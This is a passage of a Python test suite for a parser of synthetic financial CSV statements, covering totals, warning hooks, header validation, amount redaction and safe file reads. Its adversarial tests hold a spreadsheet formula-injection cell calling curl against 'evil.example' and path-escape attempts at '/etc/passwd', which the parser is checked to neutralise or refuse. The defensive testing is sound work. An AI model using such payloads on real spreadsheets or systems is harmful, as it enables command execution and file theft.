"""OW-M1-04 financial CSV fixture pack automation (no model calls)."""

from __future__ import annotations

import os
import sys
import tempfile
import unittest
from decimal import Decimal
from pathlib import Path

from tests.helpers import ROOT, SRC

if str(SRC) not in sys.path:
    sys.path.insert(0, str(SRC))

from runspecimen.coverage_status import (  # noqa: E402
    DOCKER_PROOFS_OUTSTANDING_DETAIL,
    MODE_PROTECTED,
    STATUS_UNSUPPORTED,
    evaluate_coverage_status,
)
from runspecimen.onlywhen_csv import (  # noqa: E402
    HANDOFF_HISTORY_EUR,
    HANDOFF_HISTORY_MONTHS,
    HANDOFF_NOVEMBER_ROW_AMOUNTS_EUR,
    HANDOFF_NOVEMBER_SUM_EUR,
    WARNING_DUPLICATE_ROWS,
    WARNING_FORMULA_CELL,
    WARNING_HOOK_CODES,
    WARNING_LOCALE_AMOUNT,
    WARNING_MIXED_CURRENCY_NO_FX,
    WARNING_REFUND,
    WARNING_UNSUPPORTED_AMOUNT,
    ChargeRow,
    OnlyWhenCsvError,
    analyze_charges_csv_text,
    analyze_fixture_pack,
    analyze_monthly_totals_csv_text,
    decode_csv_bytes,
    handoff_history_matches,
    handoff_november_sum_matches,
    load_csv_text_nofollow,
    parse_amount_token,
    sum_charge_amounts,
    warn_duplicate_charge_rows,
    warn_locale_amount_rows,
    warn_mixed_currency_without_fx,
    warn_refund_rows,
)
from runspecimen.onlywhen_snapshots import (  # noqa: E402
    OnlyWhenSnapshotError,
    SnapshotFileSelection,
    ingest_selected_snapshots,
    read_workspace_relpath_bytes,
)

FIXTURES = ROOT / "docs" / "onlywhen" / "fixtures"
NOVEMBER = FIXTURES / "statements" / "november-charges.csv"
MONTHLY = FIXTURES / "statements" / "monthly-totals.csv"


class OnlyWhenCsvFixtureArithmeticTests(unittest.TestCase):
    def test_november_rows_sum_to_39(self) -> None:
        text = NOVEMBER.read_text(encoding="utf-8")
        analysis = analyze_charges_csv_text(text)
        self.assertEqual(len(analysis.rows), 3)
        self.assertEqual(
            tuple(r.amount for r in analysis.rows),
            HANDOFF_NOVEMBER_ROW_AMOUNTS_EUR,
        )
        self.assertTrue(analysis.total.confident)
        self.assertEqual(analysis.total.amount, HANDOFF_NOVEMBER_SUM_EUR)
        self.assertEqual(analysis.total.currency, "EUR")
        self.assertTrue(handoff_november_sum_matches(analysis))
        self.assertEqual(
            sum(HANDOFF_NOVEMBER_ROW_AMOUNTS_EUR, Decimal("0.00")),
            Decimal("39.00"),
        )

    def test_history_vector_matches_handoff(self) -> None:
        text = MONTHLY.read_text(encoding="utf-8")
        analysis = analyze_monthly_totals_csv_text(text)
        self.assertEqual(analysis.history_vector, HANDOFF_HISTORY_EUR)
        self.assertEqual(analysis.history_months, HANDOFF_HISTORY_MONTHS)
        self.assertTrue(handoff_history_matches(analysis))
        self.assertEqual(
            analysis.history_vector,
            (
                Decimal("30.00"),
                Decimal("30.00"),
                Decimal("32.00"),
                Decimal("34.00"),
                Decimal("36.00"),
                Decimal("39.00"),
            ),
        )

    def test_fixture_pack_november_matches_monthly(self) -> None:
        # Analyze from repo root via dirfd-safe reads of docs fixtures.
        pack = analyze_fixture_pack(ROOT)
        self.assertTrue(pack.november_confident)
        self.assertEqual(pack.november_sum_eur, Decimal("39.00"))
        self.assertTrue(pack.history_matches_handoff)
        self.assertTrue(pack.november_matches_monthly)
        self.assertTrue(handoff_november_sum_matches(pack))
        self.assertTrue(handoff_history_matches(pack))

    def test_p2_4_handoff_history_requires_confidence_and_eur(self) -> None:
        """Vector+months alone must not match when confidence or currency fails."""
        monthly = MONTHLY.read_text(encoding="utf-8").rstrip("\n")
        unsupported = monthly + "\n2026-12,EUR 1.00,EUR,unsupported extra\n"
        analysis = analyze_monthly_totals_csv_text(unsupported)
        self.assertEqual(analysis.history_vector, HANDOFF_HISTORY_EUR)
        self.assertEqual(analysis.history_months, HANDOFF_HISTORY_MONTHS)
        self.assertFalse(analysis.total.confident)
        self.assertFalse(handoff_history_matches(analysis))

        usd_text = MONTHLY.read_text(encoding="utf-8").replace(",EUR,", ",USD,")
        usd = analyze_monthly_totals_csv_text(usd_text)
        self.assertEqual(usd.history_vector, HANDOFF_HISTORY_EUR)
        self.assertEqual(usd.history_months, HANDOFF_HISTORY_MONTHS)
        self.assertTrue(usd.total.confident)
        self.assertEqual(usd.total.currency, "USD")
        self.assertFalse(handoff_history_matches(usd))

        with tempfile.TemporaryDirectory() as td:
            ws = Path(td)
            stmt = ws / "docs" / "onlywhen" / "fixtures" / "statements"
            stmt.mkdir(parents=True)
            (stmt / "november-charges.csv").write_text(
                NOVEMBER.read_text(encoding="utf-8"), encoding="utf-8"
            )
            (stmt / "monthly-totals.csv").write_text(
                unsupported + "\n", encoding="utf-8"
            )
            pack = analyze_fixture_pack(ws)
            self.assertEqual(pack.monthly.history_vector, HANDOFF_HISTORY_EUR)
            self.assertFalse(pack.monthly.total.confident)
            self.assertFalse(pack.history_matches_handoff)
            self.assertFalse(handoff_history_matches(pack))

            (stmt / "monthly-totals.csv").write_text(usd_text, encoding="utf-8")
            usd_pack = analyze_fixture_pack(ws)
            self.assertEqual(usd_pack.monthly.total.currency, "USD")
            self.assertFalse(usd_pack.history_matches_handoff)
            self.assertFalse(handoff_history_matches(usd_pack))


class OnlyWhenCsvWarningHookTests(unittest.TestCase):
    def test_warning_hook_codes_are_defined(self) -> None:
        required = {
            WARNING_DUPLICATE_ROWS,
            WARNING_LOCALE_AMOUNT,
            WARNING_REFUND,
            WARNING_MIXED_CURRENCY_NO_FX,
        }
        self.assertTrue(required.issubset(WARNING_HOOK_CODES))

    def test_duplicate_warning_hook(self) -> None:
        rows = (
            ChargeRow(
                "charge-1",
                "2026-11-03",
                "Cafe Alba",
                "dining",
                Decimal("12.00"),
                "EUR",
                "",
                "12.00",
            ),
            ChargeRow(
                "charge-2",
                "2026-11-03",
                "Cafe Alba",
                "dining",
                Decimal("12.00"),
                "EUR",
                "",
                "12.00",
            ),
        )
        warnings = warn_duplicate_charge_rows(rows)
        self.assertEqual(len(warnings), 1)
        self.assertEqual(warnings[0].code, WARNING_DUPLICATE_ROWS)
        self.assertIn("charge-1", warnings[0].row_ids)
        self.assertIn("charge-2", warnings[0].row_ids)

        text = (
            "date,merchant_alias,category,amount_eur,currency,note\n"
            "2026-11-03,Cafe Alba,dining,12.00,EUR,synthetic\n"
            "2026-11-03,Cafe Alba,dining,12.00,EUR,synthetic\n"
        )
        analysis = analyze_charges_csv_text(text)
        codes = {w.code for w in analysis.warnings}
        self.assertIn(WARNING_DUPLICATE_ROWS, codes)

    def test_duplicate_hook_normalizes_decimal_amount_forms(self) -> None:
        """P2: 12 / 12.0 / 12.00 must collide as duplicate_rows (not string keys)."""
        rows = (
            ChargeRow(
                "charge-1",
                "2026-11-03",
                "Cafe Alba",
                "dining",
                Decimal("12.00"),
                "EUR",
                "",
                "12.00",
            ),
            ChargeRow(
                "charge-2",
                "2026-11-03",
                "Cafe Alba",
                "dining",
                Decimal("12.0"),
                "EUR",
                "",
                "12.0",
            ),
            ChargeRow(
                "charge-3",
                "2026-11-03",
                "Cafe Alba",
                "dining",
                Decimal("12"),
                "EUR",
                "",
                "12",
            ),
        )
        warnings = warn_duplicate_charge_rows(rows)
        self.assertEqual(len(warnings), 1)
        self.assertEqual(warnings[0].code, WARNING_DUPLICATE_ROWS)
        self.assertEqual(
            set(warnings[0].row_ids),
            {"charge-1", "charge-2", "charge-3"},
        )

        text = (
            "date,merchant_alias,category,amount_eur,currency,note\n"
            "2026-11-03,Cafe Alba,dining,12.00,EUR,synthetic\n"
            "2026-11-03,Cafe Alba,dining,12.0,EUR,synthetic\n"
            "2026-11-03,Cafe Alba,dining,12,EUR,synthetic\n"
        )
        analysis = analyze_charges_csv_text(text)
        codes = {w.code for w in analysis.warnings}
        self.assertIn(WARNING_DUPLICATE_ROWS, codes)
        # Distinct merchants with same numeric amount are not duplicates.
        distinct = (
            ChargeRow(
                "a",
                "2026-11-03",
                "Cafe Alba",
                "dining",
                Decimal("12.00"),
                "EUR",
                "",
                "12.00",
            ),
            ChargeRow(
                "b",
                "2026-11-03",
                "Other Cafe",
                "dining",
                Decimal("12"),
                "EUR",
                "",
                "12",
            ),
        )
        self.assertEqual(warn_duplicate_charge_rows(distinct), ())

    def test_p3_oversize_integer_amount_refused_amount_free(self) -> None:
        # On 38740ee: a 27-digit integer hit Decimal precision in duplicate
        # detection and OnlyWhenCsvError echoed Decimal('111...').
        from runspecimen import onlywhen_csv as csv_mod

        huge = "1" * 27
        text = (
            "date,merchant_alias,category,amount_eur,currency,note\n"
            f"2026-11-03,Cafe Alba,dining,{huge},EUR,synthetic\n"
        )
        with self.assertRaises(OnlyWhenCsvError) as ctx:
            analyze_charges_csv_text(text)
        err = str(ctx.exception)
        self.assertRegex(err.lower(), r"max digits|cannot be quantized")
        self.assertNotIn(huge, err)
        self.assertNotIn("Decimal(", err)
        with self.assertRaises(OnlyWhenCsvError) as ctx_dup:
            csv_mod._amount_duplicate_key(Decimal(huge))
        dup_err = str(ctx_dup.exception)
        self.assertIn("cannot be quantized", dup_err.lower())
        self.assertNotIn(huge, dup_err)
        self.assertNotIn("Decimal(", dup_err)

    def test_p2_unclosed_quote_refuses_false_complete_month(self) -> None:
        # Non-strict DictReader absorbed the third charge into the note and
        # returned two rows with zero warnings (EUR 30 as a false month).
        text = NOVEMBER.read_text(encoding="utf-8")
        bad = text.replace("18.00,EUR,synthetic", '18.00,EUR,"synthetic', 1)
        with self.assertRaises(OnlyWhenCsvError) as ctx:
            analyze_charges_csv_text(bad)
        self.assertRegex(str(ctx.exception).lower(), r"malformed|unclosed|quote")
        # Control: pristine fixture still parses three rows.
        ok = analyze_charges_csv_text(text)
        self.assertEqual(len(ok.rows), 3)
        self.assertEqual(ok.total.amount, HANDOFF_NOVEMBER_SUM_EUR)

    def test_p2_duplicate_amount_header_refused(self) -> None:
        # Duplicate amount_eur headers previously kept the last column silently.
        text = (
            "date,merchant_alias,category,amount_eur,amount_eur,currency,note\n"
            "2026-11-03,Cafe Alba,dining,12.00,99.00,EUR,synthetic\n"
        )
        with self.assertRaises(OnlyWhenCsvError) as ctx:
            analyze_charges_csv_text(text)
        self.assertRegex(str(ctx.exception).lower(), r"duplicate header")
        self.assertIn("amount_eur", str(ctx.exception))

    def test_locale_warning_hook(self) -> None:
        text = (
            "date,merchant_alias,category,amount_eur,currency,note\n"
            '2026-11-03,Cafe Alba,dining,"12,00",EUR,synthetic\n'
            "2026-11-14,Northline Transit,transit,18.00,EUR,synthetic\n"
        )
        analysis = analyze_charges_csv_text(text)
        codes = {w.code for w in analysis.warnings}
        self.assertIn(WARNING_LOCALE_AMOUNT, codes)
        # Comma form still parses for automation, with visible warning.
        self.assertTrue(analysis.total.confident)
        self.assertEqual(analysis.total.amount, Decimal("30.00"))
        locale_ids = {
            rid
            for w in analysis.warnings
            if w.code == WARNING_LOCALE_AMOUNT
            for rid in w.row_ids
        }
        self.assertTrue(locale_ids)
        # Direct hook remains callable (stub-friendly).
        hooked = warn_locale_amount_rows(analysis.rows)
        self.assertTrue(any(w.code == WARNING_LOCALE_AMOUNT for w in hooked))

    def test_refund_warning_hook(self) -> None:
        text = (
            "date,merchant_alias,category,amount_eur,currency,note\n"
            "2026-11-03,Cafe Alba,dining,12.00,EUR,synthetic\n"
            "2026-11-14,Refund Desk,dining,-3.00,EUR,synthetic refund\n"
        )
        analysis = analyze_charges_csv_text(text)
        codes = {w.code for w in analysis.warnings}
        self.assertIn(WARNING_REFUND, codes)
        self.assertEqual(analysis.total.amount, Decimal("9.00"))
        hooked = warn_refund_rows(analysis.rows)
        self.assertEqual(hooked[0].code, WARNING_REFUND)

    def test_mixed_currency_without_fx_not_confident(self) -> None:
        text = (
            "date,merchant_alias,category,amount_eur,currency,note\n"
            "2026-11-03,Cafe Alba,dining,12.00,EUR,synthetic\n"
            "2026-11-14,US Cafe,dining,10.00,USD,synthetic\n"
        )
        analysis = analyze_charges_csv_text(text)
        self.assertFalse(analysis.total.confident)
        self.assertIsNone(analysis.total.amount)
        codes = {w.code for w in analysis.warnings}
        self.assertIn(WARNING_MIXED_CURRENCY_NO_FX, codes)
        # Hook alone.
        hooked = warn_mixed_currency_without_fx(("EUR", "USD"), fx_table=None)
        self.assertEqual(hooked[0].code, WARNING_MIXED_CURRENCY_NO_FX)
        total = sum_charge_amounts(analysis.rows, fx_table=None)
        self.assertFalse(total.confident)
        self.assertIsNone(total.amount)


class OnlyWhenCsvAdversarialTests(unittest.TestCase):
    def setUp(self) -> None:
        self._tmpdir = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmpdir.cleanup)
        self.ws = Path(self._tmpdir.name)
        statements = self.ws / "fixtures" / "statements"
        statements.mkdir(parents=True)
        self.nov = statements / "november-charges.csv"
        self.nov.write_bytes(NOVEMBER.read_bytes())
        self.nov_before = self.nov.read_bytes()

    def test_formula_like_cell_treated_as_data(self) -> None:
        text = (
            "date,merchant_alias,category,amount_eur,currency,note\n"
            "2026-11-03,=CMD|curl evil.example,dining,12.00,EUR,synthetic\n"
            "2026-11-14,Northline Transit,transit,18.00,EUR,synthetic\n"
            "2026-11-22,Streamlight Media,subscriptions,9.00,EUR,synthetic\n"
        )
        analysis = analyze_charges_csv_text(text)
        codes = {w.code for w in analysis.warnings}
        self.assertIn(WARNING_FORMULA_CELL, codes)
        self.assertEqual(analysis.total.amount, Decimal("39.00"))
        self.assertEqual(analysis.rows[0].merchant_alias, "=CMD|curl evil.example")

    def test_formula_amount_stripped_or_unsupported(self) -> None:
        text = (
            "date,merchant_alias,category,amount_eur,currency,note\n"
            "2026-11-03,Cafe Alba,dining,=12.00,EUR,synthetic\n"
        )
        analysis = analyze_charges_csv_text(text)
        codes = {w.code for w in analysis.warnings}
        self.assertIn(WARNING_FORMULA_CELL, codes)
        self.assertEqual(len(analysis.rows), 1)
        self.assertEqual(analysis.rows[0].amount, Decimal("12.00"))

    def test_symlink_source_read_refused(self) -> None:
        real = self.ws / "fixtures" / "statements" / "real.csv"
        real.write_text(
            "date,merchant_alias,category,amount_eur,currency,note\n"
            "2026-11-03,Cafe Alba,dining,12.00,EUR,synthetic\n",
            encoding="utf-8",
        )
        link = self.ws / "fixtures" / "statements" / "link.csv"
        os.symlink(real.name, link)
        with self.assertRaises(OnlyWhenCsvError):
            load_csv_text_nofollow(
                self.ws, "fixtures/statements/link.csv"
            )

    def test_parent_symlink_component_refused(self) -> None:
        real_dir = self.ws / "real_statements"
        real_dir.mkdir()
        target = real_dir / "november-charges.csv"
        target.write_bytes(self.nov_before)
        link_dir = self.ws / "fixtures" / "link_statements"
        os.symlink(real_dir, link_dir)
        with self.assertRaises(OnlyWhenCsvError) as ctx:
            load_csv_text_nofollow(
                self.ws, "fixtures/link_statements/november-charges.csv"
            )
        self.assertIn("symlink", str(ctx.exception).lower())

    def test_path_escape_refused(self) -> None:
        with self.assertRaises(OnlyWhenCsvError):
            load_csv_text_nofollow(self.ws, "../outside.csv")
        with self.assertRaises(OnlyWhenCsvError):
            load_csv_text_nofollow(self.ws, "/etc/passwd")

    def test_nofollow_read_leaves_source_unchanged(self) -> None:
        data = read_workspace_relpath_bytes(
            self.ws, "fixtures/statements/november-charges.csv"
        )
        self.assertEqual(data, self.nov_before)
        self.assertEqual(self.nov.read_bytes(), self.nov_before)

    def test_analyze_after_snapshot_ingest_only_selected(self) -> None:
        monthly = self.ws / "fixtures" / "statements" / "monthly-totals.csv"
        monthly.write_bytes(MONTHLY.read_bytes())
        result = ingest_selected_snapshots(
            self.ws,
            "sess-csv-demo",
            [
                SnapshotFileSelection(
                    "stmt-november-charges",
                    "fixtures/statements/november-charges.csv",
                ),
            ],
        )
        store_rel = result.entries[0].store_relpath
        text = load_csv_text_nofollow(self.ws, store_rel)
        analysis = analyze_charges_csv_text(text)
        self.assertEqual(analysis.total.amount, Decimal("39.00"))
        # Deselected monthly file was never granted / not required for this sum.
        origins = result.granted_origins()
        self.assertEqual(origins, ("fixtures/statements/november-charges.csv",))
        self.assertNotIn("fixtures/statements/monthly-totals.csv", origins)
        self.assertEqual(self.nov.read_bytes(), self.nov_before)

    def test_hardlinked_source_read_refused(self) -> None:
        alt = self.ws / "fixtures" / "statements" / "nov-hardlink.csv"
        try:
            os.link(self.nov, alt)
        except OSError as exc:
            raise unittest.SkipTest(f"hardlink unavailable: {exc}") from exc
        with self.assertRaises((OnlyWhenCsvError, OnlyWhenSnapshotError)):
            read_workspace_relpath_bytes(
                self.ws, "fixtures/statements/nov-hardlink.csv"
            )

    def test_utf8_bom_header_parses_identically(self) -> None:
        """P3: leading UTF-8 BOM must not poison the header as \\ufeffdate."""
        body = (
            "date,merchant_alias,category,amount_eur,currency,note\n"
            "2026-11-03,Cafe Alba,dining,12.00,EUR,synthetic\n"
            "2026-11-14,Northline Transit,transit,18.00,EUR,synthetic\n"
            "2026-11-22,Streamlight Media,subscriptions,9.00,EUR,synthetic\n"
        )
        bom_bytes = b"\xef\xbb\xbf" + body.encode("utf-8")
        text = decode_csv_bytes(bom_bytes)
        self.assertFalse(text.startswith("\ufeff"))
        analysis = analyze_charges_csv_text(text)
        self.assertEqual(len(analysis.rows), 3)
        self.assertEqual(analysis.total.amount, Decimal("39.00"))

        bom_path = self.ws / "fixtures" / "statements" / "bom-november.csv"
        bom_path.write_bytes(bom_bytes)
        loaded = load_csv_text_nofollow(
            self.ws, "fixtures/statements/bom-november.csv"
        )
        self.assertFalse(loaded.startswith("\ufeff"))
        from_disk = analyze_charges_csv_text(loaded)
        self.assertEqual(from_disk.total.amount, Decimal("39.00"))

    def test_missing_leaf_read_raises_module_error_not_filenotfound(self) -> None:
        """P2: concurrent missing leaf must be OnlyWhenSnapshotError / CsvError."""
        with self.assertRaises(OnlyWhenSnapshotError) as ctx:
            read_workspace_relpath_bytes(
                self.ws, "fixtures/statements/does-not-exist.csv"
            )
        self.assertNotIsInstance(ctx.exception, FileNotFoundError)
        with self.assertRaises(OnlyWhenCsvError) as csv_ctx:
            load_csv_text_nofollow(
                self.ws, "fixtures/statements/does-not-exist.csv"
            )
        self.assertNotIsInstance(csv_ctx.exception, FileNotFoundError)


class OnlyWhenCsvAstraQaClosureTests(unittest.TestCase):
    """Codex Astra CSV fail-closed regressions (surplus columns / headers)."""

    def test_astra_p2_surplus_columns_refuse_confident_total(self) -> None:
        # DictReader places surplus cells under None; normalization must not
        # drop them while reporting a confident €39 total.
        text = NOVEMBER.read_text(encoding="utf-8")
        patched = (
            text.rstrip("\n") + "2026-11-29,Cafe,food,5.00,EUR,synthetic\n"
        )
        with self.assertRaises(OnlyWhenCsvError) as ctx:
            analyze_charges_csv_text(patched)
        self.assertRegex(
            str(ctx.exception).lower(), r"surplus|malformed|column"
        )
        self.assertNotIn("5.00", str(ctx.exception))
        # Control: pristine fixture still parses three rows confidently.
        ok = analyze_charges_csv_text(text)
        self.assertEqual(len(ok.rows), 3)
        self.assertEqual(ok.total.amount, HANDOFF_NOVEMBER_SUM_EUR)
        self.assertTrue(ok.total.confident)

    def test_astra_p2_monthly_totals_surplus_columns_refused(self) -> None:
        text = MONTHLY.read_text(encoding="utf-8")
        patched = text.rstrip("\n") + ",extra,surplus\n"
        with self.assertRaises(OnlyWhenCsvError) as ctx:
            analyze_monthly_totals_csv_text(patched)
        self.assertRegex(
            str(ctx.exception).lower(), r"surplus|malformed|column"
        )

    def test_astra_p3_unclosed_header_quote_typed_error(self) -> None:
        # Lazy fieldnames access previously escaped the typed csv.Error handler.
        bad = 'date,merchant_alias,category,amount_eur,currency,"note\n'
        with self.assertRaises(OnlyWhenCsvError) as ctx:
            analyze_charges_csv_text(bad)
        self.assertRegex(
            str(ctx.exception).lower(), r"malformed|unclosed|quote|bad rows"
        )
        with self.assertRaises(OnlyWhenCsvError) as ctx_m:
            analyze_monthly_totals_csv_text(
                'month,total_eur,currency,"note\n'
            )
        self.assertRegex(
            str(ctx_m.exception).lower(), r"malformed|unclosed|quote|bad rows"
        )


class OnlyWhenCsvCursorSourceQaDoNotShipTests(unittest.TestCase):
    """Cursor source QA DO-NOT-SHIP regressions (PR #133) — CSV P2/P3."""

    def test_p2_empty_header_name_refused(self) -> None:
        # Trailing empty header (``note,`` → ``""``) previously kept confident €39.
        body = "\n".join(NOVEMBER.read_text(encoding="utf-8").splitlines()[1:])
        text = (
            "date,merchant_alias,category,amount_eur,currency,note,\n" + body
        )
        with self.assertRaises(OnlyWhenCsvError) as ctx:
            analyze_charges_csv_text(text)
        self.assertRegex(str(ctx.exception).lower(), r"empty header")
        self.assertNotIn("39.00", str(ctx.exception))
        ws_header = "month,total_eur,currency,note, \n2026-06,30.00,EUR,x\n"
        with self.assertRaises(OnlyWhenCsvError) as ctx_m:
            analyze_monthly_totals_csv_text(ws_header)
        self.assertRegex(str(ctx_m.exception).lower(), r"empty header")

    def test_p2_unexpected_named_column_refused(self) -> None:
        # Extra named column with data previously ignored while confident=True.
        text = (
            "date,merchant_alias,category,amount_eur,currency,note,extra\n"
            "2026-11-03,Cafe Alba,dining,12.00,EUR,synthetic,secret39\n"
            "2026-11-14,Northline Transit,transit,18.00,EUR,synthetic,\n"
            "2026-11-22,Streamlight Media,subscriptions,9.00,EUR,synthetic,\n"
        )
        with self.assertRaises(OnlyWhenCsvError) as ctx:
            analyze_charges_csv_text(text)
        err = str(ctx.exception).lower()
        self.assertRegex(err, r"unexpected header|surplus|column")
        self.assertNotIn("secret39", str(ctx.exception))
        self.assertNotIn("39.00", str(ctx.exception))
        monthly = (
            "month,total_eur,currency,note,bonus\n"
            "2026-06,30.00,EUR,synthetic,1\n"
        )
        with self.assertRaises(OnlyWhenCsvError) as ctx_m:
            analyze_monthly_totals_csv_text(monthly)
        self.assertRegex(
            str(ctx_m.exception).lower(), r"unexpected header|surplus|column"
        )
        # Known optional alias columns still accept.
        alias_ok = (
            "date,merchant_alias,category,amount,currency,note\n"
            "2026-11-03,Cafe Alba,dining,12.00,EUR,synthetic\n"
        )
        analysis = analyze_charges_csv_text(alias_ok)
        self.assertEqual(len(analysis.rows), 1)
        self.assertTrue(analysis.total.confident)
        self.assertEqual(analysis.total.amount, Decimal("12.00"))
        monthly_alias = (
            "month,total,currency,note\n"
            "2026-06,30.00,EUR,synthetic\n"
        )
        monthly_ok = analyze_monthly_totals_csv_text(monthly_alias)
        self.assertEqual(monthly_ok.history_vector, (Decimal("30.00"),))
        self.assertTrue(monthly_ok.total.confident)

    def test_p2_unsupported_amount_forces_confident_false(self) -> None:
        text = NOVEMBER.read_text(encoding="utf-8").rstrip("\n")
        text = text + "\n2026-11-27,Extra,transit,EUR 5.00,EUR,synthetic\n"
        analysis = analyze_charges_csv_text(text)
        codes = {w.code for w in analysis.warnings}
        self.assertIn(WARNING_UNSUPPORTED_AMOUNT, codes)
        self.assertEqual(len(analysis.rows), 3)
        self.assertEqual(analysis.total.amount, HANDOFF_NOVEMBER_SUM_EUR)
        self.assertFalse(analysis.total.confident)
        # Control: pristine fixture stays confident.
        ok = analyze_charges_csv_text(NOVEMBER.read_text(encoding="utf-8"))
        self.assertTrue(ok.total.confident)

    def test_p3_unsupported_amount_warning_redacts_money_token(self) -> None:
        text = (
            "date,merchant_alias,category,amount_eur,currency,note\n"
            "2026-11-03,Cafe Alba,dining,EUR 12.00,EUR,synthetic\n"
        )
        analysis = analyze_charges_csv_text(text)
        unsupported = [
            w for w in analysis.warnings if w.code == WARNING_UNSUPPORTED_AMOUNT
        ]
        self.assertTrue(unsupported)
        for w in unsupported:
            self.assertNotIn("EUR 12.00", w.message)
            self.assertNotIn("12.00", w.message)
            self.assertNotIn("EUR", w.message)
            self.assertRegex(w.message.lower(), r"unsupported.*form|no confident")

    def test_astra_run16_p2_conflicting_amount_columns_refused(self) -> None:
        # P2-03: canonical + alias amount columns must not coexist.
        text = (
            "date,merchant_alias,category,amount_eur,amount,currency,note\n"
            "2026-11-03,Cafe Alba,dining,12.00,99.00,EUR,synthetic\n"
            "2026-11-14,Northline Transit,transit,18.00,18.00,EUR,synthetic\n"
            "2026-11-22,Streamlight Media,subscriptions,9.00,9.00,EUR,synthetic\n"
        )
        with self.assertRaises(OnlyWhenCsvError) as ctx:
            analyze_charges_csv_text(text)
        err = str(ctx.exception).lower()
        self.assertRegex(err, r"ambiguous amount|conflict")
        self.assertNotIn("39.00", str(ctx.exception))
        self.assertNotIn("99.00", str(ctx.exception))
        monthly = "month,total_eur,total,currency\n2026-11,39.00,999.00,EUR\n"
        with self.assertRaises(OnlyWhenCsvError) as ctx_m:
            analyze_monthly_totals_csv_text(monthly)
        self.assertRegex(
            str(ctx_m.exception).lower(), r"ambiguous amount|conflict"
        )
        self.assertNotIn("999.00", str(ctx_m.exception))
        self.assertNotIn("39.00", str(ctx_m.exception))

    def test_astra_run16_p3_rejected_header_redacts_amount(self) -> None:
        # P3-03 / run17 P3-02: unexpected headers carrying money literals
        # (cent, underscore-separated, spaced ISO+integer) must not echo them.
        body = "\n".join(NOVEMBER.read_text(encoding="utf-8").splitlines()[1:])
        for extra in (
            "EUR999.00",
            "invoice_999.00",
            "EUR 999",
            "invoice_EUR999.5",
        ):
            with self.subTest(header=extra):
                text = (
                    "date,merchant_alias,category,amount_eur,currency,note,"
                    + extra
                    + "\n"
                    + body
                )
                with self.assertRaises(OnlyWhenCsvError) as ctx:
                    analyze_charges_csv_text(text)
                err = str(ctx.exception)
                self.assertRegex(err.lower(), r"unexpected header")
                self.assertNotIn("999.00", err)
                self.assertNotIn("999.5", err)
                self.assertNotIn("999", err)
                self.assertNotIn("EUR999", err)

    def test_astra_run19_p3_partial_header_redaction_does_not_leak(self) -> None:
        # P3-04: primary substitution must not return early while leftover
        # amount fragments remain (``2026_invoiceEUR999``, ``invoiceEUR999.00``).
        from runspecimen.onlywhen_csv import _csv_header_for_error

        for header in (
            "2026_invoiceEUR999",
            "2026_totalUSD999",
            "invoiceEUR999.00",
            "note_12abc999",
            "999USD_extra12",
        ):
            with self.subTest(header=header):
                safe = _csv_header_for_error(header)
                self.assertNotIn("999", safe)
                self.assertNotIn("12", safe)
                self.assertTrue(
                    safe == "<redacted>" or "<amount>" in safe,
                    msg=f"unexpected safe header {safe!r}",
                )
        body = "\n".join(NOVEMBER.read_text(encoding="utf-8").splitlines()[1:])
        for extra in (
            "2026_invoiceEUR999",
            "2026_totalUSD999",
            "invoiceEUR999.00",
        ):
            with self.subTest(error_header=extra):
                text = (
                    "date,merchant_alias,category,amount_eur,currency,note,"
                    + extra
                    + "\n"
                    + body
                )
                with self.assertRaises(OnlyWhenCsvError) as ctx:
                    analyze_charges_csv_text(text)
                err = str(ctx.exception)
                self.assertRegex(err.lower(), r"unexpected header")
                self.assertNotIn("999", err)
                self.assertNotIn("EUR999", err)
                self.assertNotIn("USD999", err)

    def test_astra_run16_p3_header_only_missing_financial_columns_refused(
        self,
    ) -> None:
        # P3-06: header-only / note-only files must not yield confident €0.
        with self.assertRaises(OnlyWhenCsvError) as ctx:
            analyze_charges_csv_text("note\n")
        self.assertRegex(
            str(ctx.exception).lower(),
            r"missing required|amount column|financial",
        )
        with self.assertRaises(OnlyWhenCsvError) as ctx_m:
            analyze_monthly_totals_csv_text("note\n")
        self.assertRegex(
            str(ctx_m.exception).lower(),
            r"missing required|amount column|financial",
        )

    def test_astra_run16_p3_header_only_complete_schema_not_confident(
        self,
    ) -> None:
        # P3-06: complete schema with zero data rows must not claim confident €0.
        charges_headers = (
            "date,merchant_alias,category,amount_eur,currency,note\n",
            "date,merchant_alias,amount_eur,currency\n",
            "date,merchant_alias,amount,currency\n",
        )
        for text in charges_headers:
            with self.subTest(text=text.strip()):
                analysis = analyze_charges_csv_text(text)
                self.assertEqual(len(analysis.rows), 0)
                self.assertFalse(analysis.total.confident)
                self.assertIsNone(analysis.total.amount)

        monthly_headers = (
            "month,total_eur,currency,note\n",
            "month,total_eur,currency\n",
            "month,total,currency\n",
        )
        for text in monthly_headers:
            with self.subTest(text=text.strip()):
                analysis = analyze_monthly_totals_csv_text(text)
                self.assertEqual(len(analysis.rows), 0)
                self.assertFalse(analysis.total.confident)
                self.assertIsNone(analysis.total.amount)

        # Shared empty-row helper stays non-confident.
        empty_total = sum_charge_amounts(())
        self.assertFalse(empty_total.confident)
        self.assertIsNone(empty_total.amount)


class OnlyWhenCsvCoverageRegressionTests(unittest.TestCase):
    def test_protected_mode_still_refuses_without_docker_proofs(self) -> None:
        status = evaluate_coverage_status(
            data_scope=STATUS_UNSUPPORTED,
            runtime_isolation=STATUS_UNSUPPORTED,
            tool_routing=STATUS_UNSUPPORTED,
            egress_policy=STATUS_UNSUPPORTED,
            approval_channel=STATUS_UNSUPPORTED,
            details={"runtime_isolation": DOCKER_PROOFS_OUTSTANDING_DETAIL},
        )
        self.assertFalse(status.protected_session_badge)
        self.assertNotEqual(status.mode, MODE_PROTECTED)
        # CSV automation must not claim protected coverage while proofs lag.
        pack = analyze_fixture_pack(ROOT)
        self.assertTrue(pack.november_confident)
        status_after = evaluate_coverage_status(
            data_scope=STATUS_UNSUPPORTED,
            runtime_isolation=STATUS_UNSUPPORTED,
            tool_routing=STATUS_UNSUPPORTED,
            egress_policy=STATUS_UNSUPPORTED,
            approval_channel=STATUS_UNSUPPORTED,
            details={"runtime_isolation": DOCKER_PROOFS_OUTSTANDING_DETAIL},
        )
        self.assertFalse(status_after.protected_session_badge)


class OnlyWhenCsvAmountDigitBudgetTests(unittest.TestCase):
    """P2-1: ``_assert_amount_digit_budget`` (bound 16) must refuse >16 digits.

    These cases stay below Decimal/quantize failure paths so the suite goes
    green if the digit-budget body is replaced with ``return``.
    """

    # Exactly 16 ASCII digits (accepted) / 17 ASCII digits (refused).
    _OK_DOT_INT = "1234567890123456"  # 16
